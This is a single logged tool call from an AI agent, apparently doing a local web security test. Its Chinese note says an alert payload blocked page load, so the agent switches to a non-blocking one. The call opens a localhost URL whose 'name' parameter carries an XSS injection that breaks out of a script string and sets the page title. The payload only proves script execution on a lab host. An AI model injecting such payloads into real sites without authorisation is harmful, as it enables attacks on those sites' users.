# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: alert阻塞页面加载导致超时，改用非阻塞payload验证JS执行

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, headless打开非阻塞XSS payload，alert替换为document.title写入","directly_call_identifier":"open_nonblock_xss","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"ai-browser","timeout":10,"url":"http://127.0.0.1:32833/page?name=%22%3B%20document.title%3D%27XSS_TRIGGERED%27%3B//"},"human_readable_thought":"alert阻塞页面加载导致超时，改用非阻塞payload验证JS执行","identifier":"headless_nonblock_payload","next_movements":[],"server_name":"n/a"}
```

